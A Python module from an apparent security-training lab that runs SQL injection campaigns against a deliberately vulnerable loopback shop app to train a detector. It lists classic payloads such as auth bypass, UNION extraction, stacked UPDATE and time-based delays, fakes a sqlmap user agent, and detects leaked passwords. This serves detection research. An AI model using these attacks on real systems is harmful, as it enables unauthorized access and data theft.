"""SQL injection (SQLi) simulator - OWASP A03, CWE-89, MITRE T1190.

SQL injection happens when user input is concatenated straight into a SQL
query. The AEGIS Shop is deliberately vulnerable on three endpoints:

* ``POST /login``  - ``username`` is concatenated, so ``admin' --`` logs in
  (authentication bypass: ``--`` comments out the password check).
* ``GET /search?q=`` - a ``LIKE '%q%'`` filter; a ``UNION SELECT`` with three
  columns dumps the user table (data extraction).
* ``GET /product?id=`` - a numeric context (boolean / error / time based).

This simulator sends a mix of the classic SQLi families so the detector learns
them all:

================  ====================================================
family            idea
================  ====================================================
auth bypass       ``' OR 1=1 --`` : make the WHERE clause always true
UNION extraction  append ``UNION SELECT`` to steal other columns/tables
boolean-blind     compare ``AND 1=1`` vs ``AND 1=2`` (no data echoed)
error-based       a lone quote provokes a revealing SQL error
time-based        ``randomblob(N)`` makes the DB stall (SQLite has no SLEEP)
stacked queries   ``; UPDATE ...`` runs a second statement
================  ====================================================

Variants: ``classic`` (default), ``tool`` (fast, many payloads, sqlmap UA),
``manual`` (slow, browser UA), ``evasion`` (obfuscated payloads only).
"""
from __future__ import annotations

import re
from typing import Any, AsyncIterator

from aegis.attacks import payloads as pl
from aegis.attacks.common import (
    DEFAULT_TARGET, AttackConfig, AttackResult, Shot, enc, enc_raw, resolved_variant,
    run_http_attack,
)
from aegis.core.net import BROWSER_USER_AGENTS
from aegis.lab.accounts import LAB_USERS

FAMILY = "sqli"

# Per-variant defaults: (rate req/s, concurrency, number of source IPs, User-Agent).
_VARIANTS: dict[str, dict[str, Any]] = {
    "classic": {"rate": 8.0, "concurrency": 4, "src_n": 2, "ua": None},
    "tool": {"rate": 60.0, "concurrency": 10, "src_n": 2,
             "ua": "sqlmap/1.8.3#stable (https://sqlmap.org)"},
    "manual": {"rate": 0.6, "concurrency": 1, "src_n": 1, "ua": BROWSER_USER_AGENTS[0]},
    "evasion": {"rate": 10.0, "concurrency": 4, "src_n": 2, "ua": None},
}

# Signatures of a leaked SQL error message (error-based SQLi success).
_SQL_ERROR_RE = re.compile(
    r"sql(ite)?\b|syntax error|unrecognized token|operationalerror|near \"|"
    r"unterminated|no such column|incomplete input|malformed|integrityerror|programmingerror",
    re.IGNORECASE,
)
# Known lab passwords, longest first: finding one in a response proves the user
# table leaked (UNION extraction). Strong passwords are unique 12-char strings.
_KNOWN_PASSWORDS = sorted({u.password for u in LAB_USERS}, key=len, reverse=True)


def _leaked_password(text: str) -> str | None:
    if not text:
        return None
    for pw in _KNOWN_PASSWORDS:
        if len(pw) >= 4 and pw in text:
            return pw
    return None


def _login_body(payload: str, raw: bool) -> str:
    """Form body for a login-bypass attempt (payload goes in ``username``)."""
    user = enc_raw(payload) if raw else enc(payload)
    return f"username={user}&password={enc('x')}"


def _classify(result: AttackResult, shot: Shot, status: int, headers: Any, text: str, elapsed: float) -> None:
    """Decide whether this SQLi request achieved something and record it."""
    success = False
    low = text.lower()

    if shot.path.startswith("/login") and status == 200 and "welcome" in low:
        success = True
        result.details["auth_bypass"] = result.details.get("auth_bypass", 0) + 1

    leaked = _leaked_password(text)
    if leaked is not None:
        success = True
        rows = result.details.setdefault("leaked_rows", [])
        if leaked not in rows and len(rows) < 25:
            rows.append(leaked)

    if status >= 500 or _SQL_ERROR_RE.search(low):
        success = True
        result.details["sql_errors"] = result.details.get("sql_errors", 0) + 1

    if shot.meta.get("cat") == "time" and elapsed >= 1.0:
        success = True
        result.details["time_based"] = result.details.get("time_based", 0) + 1

    if success:
        result.successes += 1


def _plan(cfg: AttackConfig) -> AsyncIterator[Shot]:
    items = pl.build_sqli_items(cfg.variant, cfg.payload_shard or 0, cfg.n_shards, cfg.seed)

    async def gen() -> AsyncIterator[Shot]:
        rotate = 0
        # Loop the payloads so a long (duration-bounded) campaign keeps sending.
        while items:
            for cat, payload, raw in items:
                value = enc_raw(payload) if raw else enc(payload)
                if cat == "auth":
                    yield Shot("POST", "/login", body=_login_body(payload, raw),
                               content_type="application/x-www-form-urlencoded",
                               meta={"cat": cat, "payload": payload})
                elif cat == "time":
                    yield Shot("GET", f"/product?id={value}", meta={"cat": cat, "payload": payload})
                else:
                    # Alternate between the string context (search) and numeric (product).
                    if rotate % 2 == 0:
                        yield Shot("GET", f"/search?q={value}", meta={"cat": cat, "payload": payload})
                    else:
                        yield Shot("GET", f"/product?id={value}", meta={"cat": cat, "payload": payload})
                    rotate += 1
            if cfg.duration is None:        # finite run: one pass over the payloads
                break

    return gen()


async def run(target: str = DEFAULT_TARGET, **kwargs: Any) -> AttackResult:
    """Run an SQL-injection campaign against ``target`` (loopback only)."""
    variant = resolved_variant(kwargs, _VARIANTS, "classic")
    v = _VARIANTS[variant]
    kwargs["variant"] = variant
    return await run_http_attack(
        "sqli", FAMILY, target, kwargs,
        variant=variant, rate=v["rate"], concurrency=v["concurrency"], src_n=v["src_n"],
        user_agent=v["ua"], plan_factory=_plan, classify=_classify,
    )
